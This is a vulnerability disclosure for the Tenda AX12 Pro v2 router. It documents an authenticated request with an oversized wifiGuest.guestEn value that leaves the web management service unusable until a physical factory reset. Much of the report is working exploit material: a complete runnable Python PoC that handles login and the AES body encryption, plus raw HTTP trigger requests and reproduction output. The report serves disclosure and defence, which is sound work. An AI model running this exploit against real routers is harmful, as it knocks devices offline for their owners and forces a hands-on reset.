# Tenda AX12 Pro v2 - Persistent Denial of Service via Oversized wifiGuest.guestEn Value

### Information

Vendor: Tenda

Affected Product: AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router)

Affected Firmware Version: V16.03.49.44_cn (hardware version V2.0)

Vendor Homepage: https://www.tenda.com.cn/

Vendor Contact Information: Product Security Incident Response Team (PSIRT): productsecure@tenda.cn (PGP supported; official Product Security Advisory page: https://old.tendacn.com/page/securityadvisory)

![Vendor contact information](images/00_vendor_contact.png)

Affected Component: Authenticated HTTP management service (TCP/80), POST /;stok=<token>/goform/setModules?modules=wifiGuest

### Description

Tenda AX12 Pro v2 router firmware V16.03.49.44_cn (hardware version V2.0) contains an improper input validation vulnerability in the authenticated HTTP management interface for the wifiGuest configuration module. Insufficient validation of oversized values supplied to the wifiGuest.guestEn parameter in setModules requests causes the web management service to become persistently unreachable, requiring a physical WPS/RESET factory reset to restore normal operation. An authenticated attacker with access to the web management interface can exploit this issue to cause a persistent denial of service disrupting router management availability.

### Exploit Demo

**Prerequisites**
- Target: Tenda AX12 Pro v2, hardware version V2.0, firmware V16.03.49.44_cn, with the authenticated HTTP management service reachable on TCP/80.
- Valid administrator credentials for the web management interface.
- Direct network access to the web management interface for the PoC and the MSG requests.
- Physical access to the router WPS/RESET button is required for recovery, because the trigger causes the management service to remain unusable after a power cycle; a normal power cycle alone is not sufficient.

**Device identification**

![Tenda AX12 Pro v2 device label](images/01_device_label.jpg)

The device label identifies the Tenda AX12 Pro v2 (AX3000 dual-band Wi-Fi 6 router, hardware version V2.0). Serial numbers, MAC addresses, and configuration secrets are pixelated.

![Tenda AX12 Pro v2 firmware and hardware version](images/02_firmware_version.png)

The router web interface reports software version V16.03.49.44_cn and hardware version V2.0.

**Confirmed trigger surface**

| # | Trigger point | Confirmed value | Confirmed impact |
|---|---|---|---|
| 1 | `POST /;stok=<token>/goform/setModules?modules=wifiGuest`, `wifiGuest.guestEn` | 2048 literal `"1"` characters; logical JSON body 2216 UTF-8 bytes with all other `wifiGuest` fields at baseline | HTTP 200 (35-byte body), followed by loss of HTTP management reachability within approximately 1–10 seconds; a power cycle does not restore the login service (`POST /login/Auth` returns HTTP 404), and physical WPS/RESET is required. Reproduced in 3/3 controlled runs. |

The issue was identified by authenticated HTTP fuzzing of `setModules` and confirmed by manual reproduction and controlled single-parameter requests. Only `wifiGuest.guestEn` differs from the baseline request in the representative test.

**Screenshot evidence map:** Variant 1 (oversized `wifiGuest.guestEn`) → [03_poc_terminal_case1.png](images/03_poc_terminal_case1.png), [04_device_state_browser_case1.png](images/04_device_state_browser_case1.png).

**Reproduction procedure**
1. Restore the router to a clean baseline and verify that `GET /` returns HTTP 302 and login succeeds.
2. Authenticate to the router management interface with `POST /login/Auth` and retain the returned `stok`, `sign`, and session cookie.
3. Verify the clean `wifiGuest` baseline by sending the benign `setModules?modules=wifiGuest` request and reading `getModules?modules=wifiGuest`; expect HTTP 200 and the baseline field values.
4. Send `POST /;stok=<token>/goform/setModules?modules=wifiGuest` with `wifiGuest.guestEn` set to 2048 literal `"1"` characters and all other fields at baseline (see MSG and PoC).
5. Observe HTTP 200 (35-byte encrypted JSON body) for the trigger, followed by loss of root HTTP reachability; the web management page becomes unavailable with `ERR_EMPTY_RESPONSE` during the outage.
6. Power-cycle the router (off for 8 seconds, then on) and wait for boot; observe that `GET /` returns an abnormal HTTP 200 response while `POST /login/Auth` returns HTTP 404, so the management service remains unusable.
7. Hold the hardware WPS/RESET button to restore factory defaults, then reconfigure the router.

**Verification and controls**
- Trigger response: HTTP 200 (35-byte encrypted JSON body) after 1.15 s, 1.132 s, and 1.091 s in three controlled runs; the manual reproduction returned HTTP 200 in 1.12 s.
- Health transition: root HTTP changed from reachable to `ConnectTimeout` between +0.3 s and +10.5 s across runs. In the manual run shown below, HTTP 302 remained reachable at +0.3 s and timed out at +1, +2, and +4 s; at +8 and +15 s the root path returned an abnormal HTTP 200 response.
- Persistence: after an 8-second power cycle, `GET /` returned an abnormal HTTP 200 response (10,921 bytes) while `POST /login/Auth` returned HTTP 404 in every run. Automated recovery attempts failed; only a physical WPS/RESET restored normal operation.
- Controls: the other tested `wifiGuest.guestEn` values (integer `-8`, signed 64-bit integers `-9223372036854775853` and `9223372036854775846`, and string `"2147483647"`) returned HTTP 200, remained reachable during health sampling, and recovered cleanly. Baseline requests returned normal HTTP responses and the clean `wifiGuest` state read back correctly.
- Scope: exploitation requires valid administrator credentials for the web management interface.

**Manual reproduction evidence**

The captures and output excerpt below are from the actual human-run reproduction documented for this report; no screenshot or log content is synthesized. Local shell paths, private addresses, and session tokens are redacted.

Observed terminal output (excerpt from the manual reproduction record):
```text
[1/7] Checking pre-trigger health...
[Health] before trigger: HTTP 302 (reachable)
[2/7] Logged in; received session token and AES signing key
[3/7] Verifying clean wifiGuest baseline...
[Baseline] seed setModules: HTTP 200, 35 bytes
[Baseline] GET wifiGuest: HTTP 200 {"guestEn":true,"guestSSID":"Tenda_VIP","guestSSID_5g":"Tenda_VIP_5G","guestPwd":"placeholder","guestValidTime":"8","guestUpSpeed":"0","guestDownSpeed":"0"}
[4/7] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=wifiGuest with wifiGuest.guestEn = "1" x 2048 (logical body 2216 UTF-8 bytes) <<<
[4/7] Response: HTTP 200, 35 bytes after 1.12 s
[5/7] Post-trigger root health checks...
[Health] +0.3 s after trigger: HTTP 302 (reachable)
[Health] +1.0 s after trigger: ConnectTimeout (unavailable)
[Health] +2.0 s after trigger: ConnectTimeout (unavailable)
[Health] +4.0 s after trigger: ConnectTimeout (unavailable)
[Health] +8.0 s after trigger: HTTP 200 (reachable)
[Health] +15.0 s after trigger: HTTP 200 (reachable)
[6/7] Trigger health sequence finished.
[7/7] Post-power-cycle verification...
[7/7] Root GET after power cycle: HTTP 200, 10921 bytes
[7/7] Login attempt 1/3 failed: Tenda HTTP login returned non-JSON response (HTTP 404)
[7/7] Login attempt 2/3 failed: Tenda HTTP login returned non-JSON response (HTTP 404)
[7/7] Login attempt 3/3 failed: Tenda HTTP login returned non-JSON response (HTTP 404)
[RESULT] Device did NOT recover after an 8-second power cycle: /login/Auth failed (Tenda HTTP login returned non-JSON response (HTTP 404)).
[RESULT] The HTTP management service remains unusable; physical WPS/RESET is required.
```

![Manual reproduction terminal output for oversized wifiGuest.guestEn](images/03_poc_terminal_case1.png)

*Manual PoC terminal output: the 2048-character `wifiGuest.guestEn` request returns HTTP 200 with a 35-byte body after 1.12 seconds; root HTTP is unreachable from +1 s through +4 s and returns an abnormal HTTP 200 response at +8/+15 s. After an 8-second power cycle, `/login/Auth` returns HTTP 404 and the management service remains unusable.*

![Web management page unavailable after oversized wifiGuest.guestEn](images/04_device_state_browser_case1.png)

*The web management page is unavailable with `ERR_EMPTY_RESPONSE` during the post-trigger outage; the private target address is redacted.*

### POC

The following standalone Python 3 PoC reproduces the representative trigger. It requires `requests` and `pycryptodome`. Replace the placeholder target and credentials at the top of the script before execution.

```python
#!/usr/bin/env python3
"""Tenda AX12 Pro v2 oversized wifiGuest.guestEn denial-of-service PoC.

Authorized testing only. Replace the placeholder target and credential values before execution.
"""
import base64
import hashlib
import json
import time
import urllib.parse

import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

TARGET_IP = "192.0.2.10"  # replace with the authorized router IP
TARGET_PORT = 80
USERNAME = "<USERNAME>"  # replace with the web-management username
PASSWORD = "<PASSWORD>"  # replace with the web-management password
REQUEST_INTERVAL = 1.0
AES_IV = b"EU5H62G9ICGRNI43"

BASELINE_BODY = '{"wifiGuest":{"guestEn":true,"guestSSID":"Tenda_VIP","guestSSID_5g":"Tenda_VIP_5G","guestPwd":"placeholder","guestValidTime":"8","guestUpSpeed":"0","guestDownSpeed":"0"}}'
TRIGGER_BODY = json.dumps({
    "wifiGuest": {
        "guestEn": "1" * 2048,
        "guestSSID": "Tenda_VIP",
        "guestSSID_5g": "Tenda_VIP_5G",
        "guestPwd": "placeholder",
        "guestValidTime": "8",
        "guestUpSpeed": "0",
        "guestDownSpeed": "0",
    }
}, separators=(",", ":"))
assert len(TRIGGER_BODY.encode("utf-8")) == 2216


def login():
    session = requests.Session()
    payload = json.dumps({
        "userName": USERNAME,
        "password": hashlib.md5(PASSWORD.encode("utf-8")).hexdigest().upper(),
    }, separators=(",", ":"))
    response = session.post(
        f"http://{TARGET_IP}:{TARGET_PORT}/login/Auth",
        data=payload,
        headers={"Content-Type": "application/json; charset=UTF-8"},
        timeout=5,
    )
    data = response.json()
    if data.get("errCode") not in (0, "0"):
        raise RuntimeError(f"login rejected: errCode={data.get('errCode')}")
    return session, urllib.parse.unquote(str(data["stok"])), str(data["sign"])


def wrap_body(sign, plaintext):
    cipher = AES.new(sign.encode("utf-8"), AES.MODE_CBC, AES_IV)
    encrypted = cipher.encrypt(pad(plaintext.encode("utf-8"), AES.block_size))
    return json.dumps({"data": base64.b64encode(encrypted).decode("ascii")}, separators=(",", ":"))


def health(label):
    try:
        response = requests.get(f"http://{TARGET_IP}:{TARGET_PORT}/", timeout=2, allow_redirects=False)
        reachable = response.status_code in (200, 301, 302, 401, 403)
        print(f"[Health] {label}: HTTP {response.status_code} ({'reachable' if reachable else 'unavailable'})")
        return reachable
    except requests.RequestException as exc:
        print(f"[Health] {label}: {type(exc).__name__} (unavailable)")
        return False


def main():
    print("[1/5] Checking pre-trigger health...")
    if not health("before trigger"):
        return
    session, stok, sign = login()
    print("[2/5] Logged in; received session token and AES signing key")
    time.sleep(REQUEST_INTERVAL)

    url = f"http://{TARGET_IP}:{TARGET_PORT}/;stok={stok}/goform/setModules?modules=wifiGuest"
    headers = {
        "Connection": "keep-alive",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json; charset=UTF-8",
        "Referer": f"http://{TARGET_IP}/index.html",
    }

    print("[3/5] Sending benign wifiGuest baseline request...")
    baseline = session.post(url, data=wrap_body(sign, BASELINE_BODY), headers=headers, timeout=(3.05, 25))
    print(f"[3/5] Baseline response: HTTP {baseline.status_code}, {len(baseline.content)} bytes")
    time.sleep(REQUEST_INTERVAL)

    print('[4/5] >>> TRIGGER: POST /;stok=<STOK>/goform/setModules?modules=wifiGuest with wifiGuest.guestEn = "1" x 2048 (logical body 2216 UTF-8 bytes) <<<')
    started = time.time()
    try:
        response = session.post(url, data=wrap_body(sign, TRIGGER_BODY), headers=headers, timeout=(3.05, 25))
        print(f"[4/5] Response: HTTP {response.status_code}, {len(response.content)} bytes after {time.time() - started:.2f} s")
    except requests.RequestException as exc:
        print(f"[4/5] Trigger request ended with {type(exc).__name__} after {time.time() - started:.2f} s")

    print("[5/5] Post-trigger root health checks...")
    health_start = time.time()
    for delay in (0.3, 1.0, 2.0, 4.0, 8.0, 15.0):
        wait = delay - (time.time() - health_start)
        if wait > 0:
            time.sleep(wait)
        health(f"+{delay:.1f} s after trigger")


if __name__ == "__main__":
    main()
    print("[INFO] Power-cycle the router and check recovery; if /login/Auth remains HTTP 404, hold WPS/RESET.")
```

### MSG

The placeholder sequences `<STOK>`, `<SIGN>`, `<COOKIE>`, `<USERNAME>`, `<PASSWORD>`, `<TARGET_IP>` replace dynamic or private values. For authenticated POST requests the firmware expects the logical JSON body to be AES-128-CBC/PKCS7 encrypted with the per-session `sign` key and sent as `{"data":"<base64>"}`; the PoC implements this wrapping. Angle-bracket placeholders are not sent literally.

Precondition - authenticate and obtain the session token, sign key, and session cookie (not the trigger):
```http
POST /login/Auth HTTP/1.1
Host: <TARGET_IP>
Content-Type: application/json; charset=UTF-8
Content-Length: <LOGIN_BODY_LENGTH>

{"userName":"<USERNAME>","password":"<UPPERCASE_MD5(PASSWORD)>"}
```

The response is HTTP 200 JSON containing `stok=<STOK>`, `sign=<SIGN>`, and `Set-Cookie: <COOKIE>`.

>>> TRIGGER REQUEST <<<
```http
POST /;stok=<STOK>/goform/setModules?modules=wifiGuest HTTP/1.1
Host: <TARGET_IP>
Connection: keep-alive
Content-Length: 2979
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Accept: application/json, text/plain, */*
Content-Type: application/json; charset=UTF-8
Referer: http://<TARGET_IP>/index.html
Cookie: <COOKIE>

{"data":"<BASE64(AES-128-CBC-PKCS7(LOGICAL_BODY, key=<SIGN>, IV=EU5H62G9ICGRNI43))>"}
```

The logical body contains the baseline `wifiGuest` fields except `guestEn`, which is 2048 literal `"1"` characters (2216 UTF-8 bytes):
```json
{"wifiGuest":{"guestEn":"<2048 literal '1' characters>","guestSSID":"Tenda_VIP","guestSSID_5g":"Tenda_VIP_5G","guestPwd":"placeholder","guestValidTime":"8","guestUpSpeed":"0","guestDownSpeed":"0"}}
```

The PoC constructs this compact logical body directly and asserts its 2216-byte UTF-8 length.

### Credit

```text
CRFuzzer
```
